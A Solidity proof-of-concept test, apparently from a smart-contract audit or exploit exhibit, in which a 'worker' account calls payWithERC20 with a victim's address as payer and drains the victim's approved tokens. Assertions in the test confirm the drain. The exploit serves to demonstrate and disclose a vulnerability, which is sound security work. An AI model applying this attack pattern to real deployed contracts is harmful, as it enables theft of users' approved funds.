// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_526_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant WORKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupVictim();
        _victim(VICTIM);
        _attacker(WORKER);
        _protocol(address(blueprint));
        _attack();
        assertEq(mockToken.balanceOf(WORKER), 100e18, "worker did not drain victim");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim funds not lost");
    }

    function _setupVictim() private {
        mockToken.mint(VICTIM, 100e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 100e18);
    }

    function _attack() private {
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");
        vm.prank(WORKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, WORKER);
    }
}
